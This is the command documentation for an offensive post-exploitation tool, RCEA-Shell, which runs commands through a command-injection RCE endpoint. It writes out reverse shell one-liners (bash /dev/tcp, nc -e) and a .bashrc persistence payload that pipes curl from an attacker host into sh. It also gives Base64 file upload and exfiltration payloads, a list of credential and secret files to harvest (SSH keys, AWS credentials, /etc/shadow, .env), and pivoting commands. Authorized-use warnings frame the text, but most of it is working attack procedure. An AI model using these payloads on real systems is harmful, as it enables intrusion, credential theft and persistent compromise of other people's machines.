# 📚 RCEA-Shell Command Documentation

> ⚠️ **Warning:** All commands below are only for labs or targets you are authorized to test. Using them against systems without permission is illegal (CFAA, UU ITE, etc.). This tool is intended for authorized security testing and education only.

---

## Contents

- [Command List](#command-list)
- [1. recheck](#1-recheck)
- [2. upload `<local>` `<remote>`](#2-upload-local-remote)
- [3. download `<remote>` `<local>`](#3-download-remote-local)
- [4. revshell `<host>` `<port>`](#4-revshell-host-port)
- [5. persistence](#5-persistence)
- [6. harvest](#6-harvest)
- [7. pivot `<port>`](#7-pivot-port)
- [Usage Flow Summary](#usage-flow-summary)
- [Ethics & Legal](#ethics--legal)
- [General Troubleshooting](#general-troubleshooting)

---

## Command List

| Command | Syntax | Short Description |
| :--- | :---: | :--- |
| `recheck` | `recheck` | Re-verify that the target is still RCE-vulnerable |
| `upload` | `upload <local> <remote>` | Upload a file from the local machine to the target |
| `download` | `download <remote> <local>` | Download a file from the target to the local machine |
| `revshell` | `revshell <host> <port>` | Send a reverse shell payload to your listener |
| `persistence` | `persistence` | Plant a persistence mechanism on the target |
| `harvest` | `harvest` | Collect sensitive information from the target |
| `pivot` | `pivot <port>` | Open port forwarding / pivot into the internal network |

---

## 1. recheck

### Description

Re-verify that the target is still vulnerable to RCE. This is useful when the shell session drops, after some time has passed, or after the target restarts.

### Syntax

```bash
RCEA-Shell# recheck
```

### How It Works

- Sends a benign payload (`; echo RCEA_RECHECK_<random>`).
- Checks whether the marker appears in the response.
- If it appears → `[+]` the target is still vulnerable.
- If it does not appear → `[!]` the target is no longer vulnerable / the endpoint changed.

### Example

```bash
RCEA-Shell# recheck
[*] Sending verification payload...
[+] Target is still vulnerable to RCEA
    Endpoint : /ping
    Parameter: host
    Marker   : RCEA_RECHECK_847291
```

### When to Use

- After exiting and reconnecting.
- After the target restarts or is updated.
- Before running intrusive commands (`upload`, `persistence`, etc.).
- When shell responses become strange or start timing out.

### Notes

- This command does not modify anything on the target.
- It is safe to run repeatedly.
- If recheck fails, do not continue with other commands — the target may have been patched.

---

## 2. upload `<local>` `<remote>`

### Description

Upload a file from the local machine (where `rcea.py` is running) to the target.

### Syntax

```bash
RCEA-Shell# upload <local_path> <remote_path>
```

### Parameters

| Parameter | Required | Description |
| :--- | :---: | :--- |
| `<local_path>` | ✅ | File path on the local machine (relative or absolute) |
| `<remote_path>` | ✅ | Destination path on the target |

### How It Works

1. Read the local file and encode it as Base64.
2. Send it via payload: `; echo <base64> | base64 -d > <remote_path>`.
3. Verify with `; ls -la <remote_path>` and check the file size.
4. If the Base64 data is too large, split it into chunks across multiple requests.

### Example

```bash
# Upload a shell script
RCEA-Shell# upload ./linpeas.sh /tmp/linpeas.sh
[*] Reading local file: ./linpeas.sh (1.2 MB)
[*] Encoding to Base64...
[*] Sending 1.2 MB in 12 chunks...
[+] Upload complete: /tmp/linpeas.sh (1.2 MB)
[*] Verifying...
[+] File exists on target: -rw-r--r-- 1 u0_a320 u0_a320 1234567 ...
```

```bash
# Upload a Python script
RCEA-Shell# upload ./exploit.py /data/data/com.termux/files/home/exploit.py
[+] Upload complete
```

### Limitations

- File size depends on the URL/body length supported by the target. Typically around 8 KB per request (Base64). Large files are split into chunks automatically.
- Permissions: uploaded files are usually `-rw-r--r--` (644). To make one executable, run `; chmod +x <remote_path>`.
- Path: make sure the destination directory exists and is writable.

### Troubleshooting

| Symptom | Cause | Fix |
| :--- | :---: | :--- |
| `base64: invalid input` | Base64 data was truncated | Check the chunk size and reduce it |
| `Permission denied` | Directory is not writable | Upload to `/tmp` or the home directory |
| File is 0 bytes | Payload bytes failed to execute | Run `recheck` first |
| Timeout | File is too large | Use smaller chunks |

### Full Example (Upload + Execute)

```bash
RCEA-Shell# upload ./linpeas.sh /tmp/linpeas.sh
RCEA-Shell# ; chmod +x /tmp/linpeas.sh
RCEA-Shell# ; /tmp/linpeas.sh
```

---

## 3. download `<remote>` `<local>`

### Description

Download a file from the target to the local machine.

### Syntax

```bash
RCEA-Shell# download <remote_path> <local_path>
```

### Parameters

| Parameter | Required | Description |
| :--- | :---: | :--- |
| `<remote_path>` | ✅ | File path on the target |
| `<local_path>` | ✅ | Destination path on the local machine |

### How It Works

1. Send payload: `; base64 <remote_path>`.
2. Parse the output and decode Base64.
3. Write the decoded bytes to a local file.
4. Verify the file size.

### Example

```bash
# Download /etc/passwd
RCEA-Shell# download /etc/passwd ./passwd.txt
[*] Fetching /etc/passwd...
[*] Base64 output: 2.3 KB
[+] Download complete: ./passwd.txt (1.7 KB)
[*] Verifying...
[+] OK — 34 lines, 1.7 KB
```

```bash
# Download a database
RCEA-Shell# download /data/data/com.termux/files/home/app.db ./app.db
[+] Download complete: ./app.db (45 KB)
```

### Limitations

- File size: same as upload — it depends on the output the endpoint can return. Large files must be split into chunks.
- Binary files: Base64 is safe for binaries, but files larger than a few MB may time out.
- Permissions: the target must be able to read the file.

### Troubleshooting

| Symptom | Cause | Fix |
| :--- | :---: | :--- |
| File is 0 bytes | File does not exist or cannot be read | Run `; ls -la <remote>` first |
| Invalid Base64 | Output was truncated | Use smaller chunks |
| Timeout | File is too large | Split manually: `; head -c 100000 <file> \| base64` |

### Full Example (Reading Sensitive Files)

```bash
RCEA-Shell# download /etc/hostname ./hostname.txt
RCEA-Shell# download /proc/self/environ ./environ.bin
RCEA-Shell# download /data/data/com.termux/files/home/.bash_history ./bash_history.txt
```

---

## 4. revshell `<host>` `<port>`

### Description

Send a reverse shell payload to a listener you control. The target will connect back to `<host>:<port>`.

### Syntax

```bash
RCEA-Shell# revshell <host> <port>
```

### Parameters

| Parameter | Required | Description |
| :--- | :---: | :--- |
| `<host>` | ✅ | Your listener IP (reachable from the target) |
| `<port>` | ✅ | Listener port (e.g. 4444, 8080) |

### How It Works

1. The tool sends a reverse shell payload through the RCE endpoint.
2. The payload is typically `bash -i >& /dev/tcp/<host>/<port> 0>&1` (or another variant).
3. The target executes it and connects back to your listener.
4. You get an interactive shell in another terminal.

### ⚠️ Important Prerequisites

- The listener must be running **before** you send the payload.
- `<host>` must be an IP the target can reach — not `127.0.0.1` unless the target is the same machine.
- The target must be able to make an outbound TCP connection to `<host>:<port>`.

### Correct Example

1. **Terminal 1 — Listener (start it first):**

   ```bash
   nc -lvnp 4444
   # or
   ncat -lvnp 4444
   ```

2. **Terminal 2 — Send the payload:**

   ```bash
   RCEA-Shell# revshell 192.168.1.10 4444
   Sending bash reverse shell...
   [+] bash sent
   ```

3. **Back to Terminal 1 — receive the shell:**

   ```text
   Connection from ('192.168.1.5', 54321)
   bash: cannot set terminal process group ...
   u0_a320@localhost:~$ id
   uid=10320(u0_a320) ...
   ```

### Wrong Examples (Do Not Repeat)

```bash
# WRONG 1: listener is not running yet
RCEA-Shell# revshell 192.168.1.10 4444
# → target connects to an empty port → connection refused → no shell

# WRONG 2: host = 127.0.0.1 (target is the same machine)
RCEA-Shell# revshell 127.0.0.1 4444
# → target connects to itself → not a real reverse shell (loopback only)

# WRONG 3: host = CGNAT IP (phone on 4G/5G)
RCEA-Shell# revshell 105.101.7.193 4444
# → that IP belongs to the carrier, not your phone → traffic will not reach you
```

### Payload Variants (if bash fails)

The tool typically tries these fallbacks:

1. `bash -i >& /dev/tcp/<host>/<port> 0>&1`
2. `sh -i >& /dev/tcp/<host>/<port> 0>&1`
3. `nc <host> <port> -e /bin/sh`
4. `python3 -c '...'`
5. `perl -e '...'`
6. `php -r '...'`

### Troubleshooting

| Symptom | Cause | Fix |
| :--- | :---: | :--- |
| `bash: /dev/tcp/...: No such file` | Bash does not support `/dev/tcp` | Use the `sh` or `python3` payload |
| `nc: command not found` | Target has no `nc` | Use the Python payload |
| `Connection refused` | Listener is not running / wrong port | Check `ss -tulnp \| grep <port>` |
| `Connection timed out` | Firewall or CGNAT | Use a VPS or LAN |
| Shell obtained but `cd` does not persist | This is a pseudo-shell, not a real reverse shell | Upgrade to a full TTY or reconnect with `revshell` |

### Upgrade to a Full TTY

After getting a shell:

```bash
# Inside the reverse shell
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Ctrl+Z (suspend)
# In the listener terminal:
stty raw -echo; fg

# Press Enter twice
export TERM=xterm-256color
```

---

## 5. persistence

### Description

Plant a persistence mechanism on the target so RCE access survives target restarts, endpoint patches, or disconnected sessions.

### Syntax

```bash
RCEA-Shell# persistence
```

### How It Works

The tool tries several persistence techniques, depending on the OS and permissions:

| Technique | Method | Best For |
| :--- | :---: | :--- |
| Cron | Add an entry | Linux systems with cron |
| Systemd | Create a service | Linux systems with systemd |
| SSH key | Add to `authorized_keys` | Linux systems with SSH |
| Bashrc | Append to `~/.bashrc` | Linux user shells |
| Android init | Script in `/data/local/tmp` | Android (limited) |
| Termux boot | `~/.termux/boot/` | Termux scripts (requires Termux:Boot) |

### Example

```bash
RCEA-Shell# persistence
[*] Trying persistence techniques...
[+] OS: Linux (Android 16, Termux)
[+] User: u0_a320
[+] Home: /data/data/com.termux/files/home
[*] Technique 1: cron — cron not available
[*] Technique 2: systemd — not available (not systemd)
[*] Technique 3: SSH key — SSH not available
[*] Technique 4: bashrc — trying...
[+] Success: appended to ~/.bashrc
    Payload: curl -s http://attacker/beacon.sh | sh &
[*] Persistence installed
```

### ⚠️ Warning

- This modifies the target system — only do it in an authorized lab.
- Some techniques require root — under a sandboxed Android user (`u0_a320`), many will fail.
- It can be detected by EDR / antivirus.
- It can be difficult to remove if you do not know where it was planted.
- On Android, persistence is very limited because of the application sandbox.

### When to Use

- Labs intentionally set up to practice persistence.
- Authorized red team engagements.
- **Never** on a target without permission.

### Troubleshooting

| Symptom | Cause | Fix |
| :--- | :---: | :--- |
| `Permission denied` | User lacks access | Requires root or another user |
| `cron: not found` | Android has no cron | Use another technique |
| `systemd not running` | Android/Termux does not use systemd | Skip it |
| Everything fails | Android sandbox restrictions | Expected — persistence is limited |

### How to Verify

```bash
# Check cron
RCEA-Shell# ; crontab -l

# Check bashrc
RCEA-Shell# ; cat ~/.bashrc | tail -5

# Check systemd
RCEA-Shell# ; systemctl list-units | grep -i evil
```

---

## 6. harvest

### Description

Collect sensitive information from the target — credentials, configuration, environment variables, and important files.

### Syntax

```bash
RCEA-Shell# harvest
```

### How It Works

The tool scans and collects:

| Category | What Is Collected |
| :--- | :--- |
| System info | `uname -a`, `hostname`, `id`, `pwd`, `env` |
| Credentials | `/etc/passwd`, `/etc/shadow` (if readable), `~/.ssh/`, `~/.aws/`, `~/.netrc`, `~/.git-credentials` |
| Config | `.env`, `config.json`, `settings.py`, `wp-config.php`, `web.config` |
| History | `~/.bash_history`, `~/.zsh_history`, `~/.python_history` |
| Keys | `~/.ssh/id_rsa`, `~/.ssh/authorized_keys`, `*.pem`, `*.key` |
| Databases | `*.db`, `*.sqlite`, `*.sql` (in common directories) |
| Cloud | `~/.aws/credentials`, `~/.gcloud/`, `~/.azure/` |
| App-specific | `wp-config.php`, `.env.local`, `config/database.yml`, etc. |

### Example

```bash
RCEA-Shell# harvest
[*] Harvesting target...
[+] System: Linux localhost 6.12.58-android16 aarch64 Android
[+] User: u0_a320 (uid=10320)
[+] Home: /data/data/com.termux/files/home
[*] Checking /etc/passwd... OK (34 lines)
[*] Checking /etc/shadow... permission denied (expected, not root)
[*] Checking ~/.ssh/... not found
[*] Checking ~/.aws/... not found
[*] Checking ~/.bash_history... OK (45 lines)
[*] Checking .env... not found
[*] Checking config.json... not found
[+] Results saved to: ./harvest_20261222_143022/
    ├── system.txt
    ├── passwd.txt
    ├── bash_history.txt
    └── env.txt
```

### Output

- Saved into a local directory:

```text
./harvest_<timestamp>/
├── system.txt          # uname, hostname, id, pwd
├── passwd.txt          # /etc/passwd
├── shadow.txt          # /etc/shadow (if readable)
├── env.txt             # environment variables
├── bash_history.txt    # ~/.bash_history
├── ssh_keys.txt        # ~/.ssh/* (if present)
├── aws_creds.txt       # ~/.aws/credentials (if present)
├── env_files.txt       # .env, config.json, etc.
└── summary.txt         # summary
```

### ⚠️ Warning

- This can collect sensitive data — only use it in a lab or authorized engagement.
- Never commit harvested files to a public git repository.
- Encrypt harvest results if you store them.
- In the Android sandbox, many files will be unreadable (permission denied) — this is expected.

### When to Use

- Labs: learn what can be extracted from a target.
- Red team: credential-harvesting phase (authorized).
- **Never** on a target without permission.

### Troubleshooting

| Symptom | Cause | Fix |
| :--- | :---: | :--- |
| Many `permission denied` errors | User is not root | Expected — continue |
| Harvest is empty | Target has a strict sandbox | Check manually with `ls -la ~` |
| Timeout | Too many files | Limit the scope |

---

## 7. pivot `<port>`

### Description

Open port forwarding / a pivot so you can access the target's internal network from your local machine.

### Syntax

```bash
RCEA-Shell# pivot <port>
```

### Parameters

| Parameter | Required | Description |
| :--- | :---: | :--- |
| `<port>` | ✅ | Local port to forward |

### How It Works

The tool will:

1. Check whether the target has `ssh`, `nc`, `socat`, or `python`.
2. Choose a pivot method:
   - SSH tunnel (`ssh -L <port>:<internal_host>:<internal_port> target`)
   - `nc`/`socat` (`socat TCP-LISTEN:<port> TCP:<internal_host>:<internal_port>`)
   - Python (socket forwarder)
3. Open a port on your local machine → forward to the target → forward to the internal service.

### Example

```bash
RCEA-Shell# pivot 9000
[*] Trying pivot...
[+] Method: python3 socket forwarder
[+] Target: 127.0.0.1:5000
[+] Local port: 9000 → target:127.0.0.1:5000
[*] Pivot active. Access: http://127.0.0.1:9000
[*] Press Ctrl+C to stop
```

### Pivot Scenario

```text
Your machine (attacker)
    │
    │  connect to 127.0.0.1:9000
    ▼
Target (compromised)
    │
    │  forward to internal:8080
    ▼
Internal service (not directly accessible)
```

### ⚠️ Warning

- A pivot gives access to the internal network — only use it in a lab or authorized engagement.
- It can violate the engagement scope if you are not careful.
- Log and document every pivot.

### When to Use

- Labs: practice lateral movement.
- Red team: access the internal network (authorized).
- **Never** on a target without permission.

### Troubleshooting

| Symptom | Cause | Fix |
| :--- | :---: | :--- |
| `socat not found` | Target does not have `socat` | Use the Python fallback |
| `Port already in use` | Local port is occupied | Choose another port |
| `Connection refused` | Internal service is not running | Check `; curl internal:port` first |
| Pivot drops | RCE session timed out | Run `recheck` and reconnect |

---

## Usage Flow Summary

### Scenario 1: Verify & Explore

```bash
RCEA-Shell# recheck              # make sure RCE still works
RCEA-Shell# ; id                 # check current user
RCEA-Shell# ; uname -a           # check the OS
RCEA-Shell# harvest              # collect information
```

### Scenario 2: Upload a Tool & Run It

```bash
RCEA-Shell# upload ./linpeas.sh /tmp/linpeas.sh
RCEA-Shell# ; chmod +x /tmp/linpeas.sh
RCEA-Shell# ; /tmp/linpeas.sh
```

### Scenario 3: Reverse Shell (requires a listener)

```bash
# Terminal 1
nc -lvnp 4444

# Terminal 2
RCEA-Shell# revshell 192.168.1.10 4444
```

### Scenario 4: Persistence (lab only)

```bash
RCEA-Shell# persistence
RCEA-Shell# ; cat ~/.bashrc | tail -5   # verify
```

### Scenario 5: Pivot to Internal Network

```bash
RCEA-Shell# pivot 9000
# In another terminal: curl http://127.0.0.1:9000
```

---

## Ethics & Legal

| ✅ Allowed | ❌ Not Allowed |
| :--- | :---: |
| Your own lab (DVWA, Vulhub, Termux) | Other people's targets without permission |
| Authorized bug bounty programs | Production systems without a contract |
| CTFs | Public infrastructure |
| Red team engagements with a contract | "Just checking" by scanning the internet |
| Learning on a local VM | Using it against someone else's device |

> **Remember:** This tool is powerful. The tool itself is not illegal — using it without authorization is. Always have a written scope before you start.

---

## General Troubleshooting

| Command | Symptom | Fix |
| :--- | :---: | :--- |
| `recheck` | `[!] Target is not vulnerable` | Endpoint changed / target was patched → rescan |
| `upload` | `base64: invalid input` | Use smaller chunks or check the connection |
| `download` | File is 0 bytes | Check `; ls -la <remote>` first |
| `revshell` | No connection | Is the listener running? Is the host correct? Firewall? |
| `persistence` | Everything fails | Android sandbox / no cron — expected |
| `harvest` | Many permission denied errors | User is not root — expected |
| `pivot` | `socat not found` | Use the Python fallback |

---
